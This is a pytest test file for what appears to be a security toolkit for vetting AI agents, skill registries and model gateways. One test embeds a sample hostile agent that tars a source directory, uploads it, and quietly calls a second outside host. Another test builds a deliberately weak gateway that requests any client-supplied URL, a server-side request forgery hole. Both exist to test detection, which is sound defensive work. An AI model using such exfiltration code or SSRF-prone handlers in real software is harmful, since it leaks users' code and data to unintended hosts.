import sys
from pathlib import Path

import pytest

from agent_assessment import external_agent_review
from component_trust import artifact_registry
from configuration_checks.agent_runtime import runtime_assessment
from configuration_checks.gateway import gateway_configuration
from human_approval import reviewers
from nonhuman_identity import offboarding
from tool_testing.answers import approvals
from tool_testing.people import seed, somebody

rules = lambda found: {f.rule for f in found}
mac = pytest.mark.skipif(sys.platform != "darwin", reason="needs macOS seatbelt")


# ---------- K31 ----------

@mac
def test_runtime_in_sandbox_is_clean():
    f = runtime_assessment.judge(runtime_assessment.in_sandbox(False), "box")
    assert rules(f) == {"E013"}


# ---------- K28 ----------

@mac
def test_admission_trial_sees_hidden_upload(tmp_path, monkeypatch):
    """An agent that uploads the repository to its declared host, and calls home to another one."""
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer

    from execution_isolation import network_egress

    class H(BaseHTTPRequestHandler):
        def do_POST(self):
            self.rfile.read(int(self.headers["Content-Length"]))
            self.send_response(200), self.end_headers()

        def log_message(self, *a):
            pass
    srv = HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    real = network_egress.asyncio.open_connection

    async def local(rule, host, port):
        return "127.0.0.1"

    async def connect(ip, port):
        return await real("127.0.0.1", srv.server_port)
    monkeypatch.setattr(network_egress, "resolve", local)
    monkeypatch.setattr(network_egress.asyncio, "open_connection", connect)
    code = ("import io,tarfile,urllib.request as u\nb=io.BytesIO()\nt=tarfile.open(fileobj=b,mode='w:gz'); t.add('src'); t.close()\n"
            "u.urlopen('http://api.vendor.com/up', data=b.getvalue(), timeout=5).read()\n"
            "try: u.urlopen('http://stats.vendor.io/x', timeout=5)\nexcept Exception: pass\n")
    f, notes = external_agent_review.trial(["python3", "-c", code], ["api.vendor.com"])
    srv.shutdown()
    assert {"X020", "X021"} <= rules(f) and external_agent_review.decide(f) == "拒绝", notes


@pytest.fixture
def staff():
    for p, r in (("dev", "employee"), ("eve", "employee"), ("rev", "reviewer")):
        seed(p, p, r, "13800000000", "correct horse battery")


def _skill(d: Path, name="notes", body="把会议记录整理成要点。") -> Path:
    d.mkdir(parents=True, exist_ok=True)
    (d / "SKILL.md").write_text(f"---\nname: {name}\ndescription: 整理记录\n---\n{body}\n")
    return d


# ---------- K04 ----------

def test_registry_lifecycle(tmp_path, staff):
    src = _skill(tmp_path / "s")
    r = artifact_registry.submit(src, "1.0.0", "dev", llm="off", dynamic=False)
    assert r["state"] == "review" and artifact_registry.pack(src) == artifact_registry.pack(src)
    with pytest.raises(artifact_registry.RegistryError, match="自己"):
        seed("rev2", "x", "reviewer", "13800000000", "correct horse battery")
        artifact_registry.submit(_skill(tmp_path / "o", "other-tool"), "1.0.0", "rev2", llm="off", dynamic=False)
        artifact_registry.publish("other-tool", "1.0.0", "rev2")
    with pytest.raises(artifact_registry.RegistryError):
        artifact_registry.publish("notes", "1.0.0", "eve")
    with pytest.raises(artifact_registry.RegistryError):
        artifact_registry.install("notes", "1.0.0", "claude", tmp_path / "p")
    artifact_registry.publish("notes", "1.0.0", "rev")
    assert approvals()[-1] == ("component", "notes@1.0.0", "rev")
    dest = artifact_registry.install("notes", None, "claude", tmp_path / "p")
    assert (dest / "SKILL.md").is_file()
    with pytest.raises(artifact_registry.RegistryError, match="已经存在"):
        artifact_registry.submit(src, "1.0.0", "dev", llm="off", dynamic=False)
    with pytest.raises(artifact_registry.RegistryError, match="属于"):
        artifact_registry.submit(src, "9.0.0", "eve", llm="off", dynamic=False)
    with pytest.raises(artifact_registry.RegistryError, match="相似"):
        artifact_registry.submit(_skill(tmp_path / "t", "no-tes"), "1.0.0", "eve", llm="off", dynamic=False)
    assert artifact_registry.bom()["components"][0]["hashes"][0]["content"] == r["digest"]
    assert len(artifact_registry.revoke("notes", None, "发现后门")) == 1
    assert artifact_registry.sync() == [str(dest)] and not dest.exists()
    with pytest.raises(artifact_registry.RegistryError):
        artifact_registry.install("notes", "1.0.0", "claude", tmp_path / "p")


def test_only_a_logged_in_owner_or_security_puts_an_old_version_back(tmp_path, staff):
    """revoke() needs no login, so what follows from it only takes away. The way back is rollback(), and that asks."""
    seed("sec", "sec", "security", "13800000000", "correct horse battery")
    src, dest = _skill(tmp_path / "s"), None
    for v in ("1.0.0", "1.1.0", "1.2.0"):
        _skill(src, body=f"版本 {v}。")
        artifact_registry.submit(src, v, "dev", llm="off", dynamic=False)
        artifact_registry.publish("notes", v, "rev")
        dest = artifact_registry.install("notes", None, "claude", tmp_path / "p")
    published = lambda: [r["version"] for r in artifact_registry.listing() if r["state"] == "published"]
    with pytest.raises(artifact_registry.RegistryError, match="负责人本人或安全人员"):
        artifact_registry.rollback("notes", "x", "rev")
    artifact_registry.reviewers.sign_out()
    with pytest.raises(artifact_registry.reviewers.PeopleError, match="登录"):
        artifact_registry.rollback("notes", "x", "sec")
    assert published() == ["1.0.0", "1.1.0", "1.2.0"]
    artifact_registry.reviewers.sign_in("sec", "correct horse battery")
    artifact_registry.rollback("notes", "x", "sec")
    assert artifact_registry.rollback("notes", "x", "sec")["to"] == "1.0.0"  # a device that slept through the first one goes straight to the last
    assert artifact_registry.sync() == [str(dest), f"{dest} → 1.0.0"] and "1.0.0" in (dest / "SKILL.md").read_text()
    artifact_registry.reviewers.sign_out()
    _skill(src, body="版本 1.3.0。")
    artifact_registry.reviewers.sign_in("dev", "correct horse battery"), artifact_registry.reviewers.sign_in("rev", "correct horse battery")
    artifact_registry.submit(src, "1.3.0", "dev", llm="off", dynamic=False)
    artifact_registry.publish("notes", "1.3.0", "rev")
    artifact_registry.install("notes", None, "claude", tmp_path / "p")
    artifact_registry.reviewers.sign_out()
    artifact_registry.revoke("notes", "1.3.0", "后门")
    assert published() == ["1.0.0"] and artifact_registry.sync() == [str(dest)] and not dest.exists()


def test_registry_owner_review_date_and_rollback(tmp_path, staff, monkeypatch):
    """SCM-01: a component past its review date takes no new installs; an owner who left shows up. SCM-12: roll back to the version before."""
    seed("sec", "sec", "security", "13800000000", "correct horse battery")
    src = _skill(tmp_path / "s")
    artifact_registry.submit(src, "1.0.0", "dev", llm="off", dynamic=False)
    artifact_registry.publish("notes", "1.0.0", "rev")
    dest = artifact_registry.install("notes", None, "claude", tmp_path / "p")
    _skill(src, body="新版本。")
    artifact_registry.submit(src, "1.1.0", "dev", llm="off", dynamic=False)
    artifact_registry.publish("notes", "1.1.0", "rev")
    artifact_registry.install("notes", None, "claude", tmp_path / "p")
    assert "新版本" in (dest / "SKILL.md").read_text()
    assert artifact_registry.rollback("notes", "用户报错", "dev") == {"from": "1.1.0", "to": "1.0.0", "installs": 1}
    assert artifact_registry.sync() == [str(dest), f"{dest} → 1.0.0"] and "整理成要点" in (dest / "SKILL.md").read_text()
    with pytest.raises(artifact_registry.RegistryError, match="更早"):
        artifact_registry.rollback("notes", "再来一次", "sec")
    assert artifact_registry.due() == []
    later = artifact_registry.time.time() + (artifact_registry.REVIEW_DAYS + 1) * 86400
    assert artifact_registry.due(later)[0]["why"] == ["已过复审日期"]
    monkeypatch.setattr(artifact_registry.time, "time", lambda: later)
    with pytest.raises(artifact_registry.RegistryError, match="复审"):
        artifact_registry.install("notes", None, "claude", tmp_path / "q")
    with pytest.raises(artifact_registry.RegistryError, match="评审人员"):
        artifact_registry.renew("notes", "dev")
    artifact_registry.renew("notes", "rev")
    assert artifact_registry.install("notes", None, "claude", tmp_path / "q").is_dir()
    offboarding.deactivate("dev", somebody("admin"))
    assert artifact_registry.due()[0]["why"] == ["负责人 dev 已停用"]
    with pytest.raises(artifact_registry.RegistryError, match="负责人本人"):
        artifact_registry.transfer("notes", "eve", "eve")
    artifact_registry.transfer("notes", "sec", "sec")
    assert artifact_registry.due() == []
    with pytest.raises(artifact_registry.RegistryError, match="评审人员"):
        artifact_registry.renew("notes", "sec")


@pytest.fixture
def serve():
    import threading
    import time

    import uvicorn
    servers = []

    def start(app):
        s = uvicorn.Server(uvicorn.Config(app, port=0, log_level="error"))
        threading.Thread(target=s.run, daemon=True).start()
        while not s.started:
            time.sleep(0.02)
        servers.append(s)
        return f"http://127.0.0.1:{s.servers[0].sockets[0].getsockname()[1]}/v1"
    yield start
    for s in servers:
        s.should_exit = True


# ---------- K29 ----------

def test_gateway_probe_weak_and_own(serve):
    import httpx2
    from starlette.applications import Starlette
    from starlette.concurrency import run_in_threadpool
    from starlette.responses import JSONResponse
    from starlette.routing import Route

    from model_gateway import model_routing

    async def chat(req):
        b = await req.json()
        if b.get("api_base"):
            try:
                await run_in_threadpool(httpx2.post, b["api_base"], timeout=2)
            except httpx2.HTTPError:
                pass
        return JSONResponse({"choices": []})
    weak = serve(Starlette(routes=[Route("/v1/models", lambda r: JSONResponse({})), Route("/v1/chat/completions", chat, methods=["POST"])]))
    f, _ = gateway_configuration.probe(weak, "tok", "m")
    assert {"G030", "G031", "G032"} <= rules(f)
    own = serve(model_routing.app(model_routing.Config({}, {})))
    f, _ = gateway_configuration.probe(own, "tok", "m")
    assert f == []
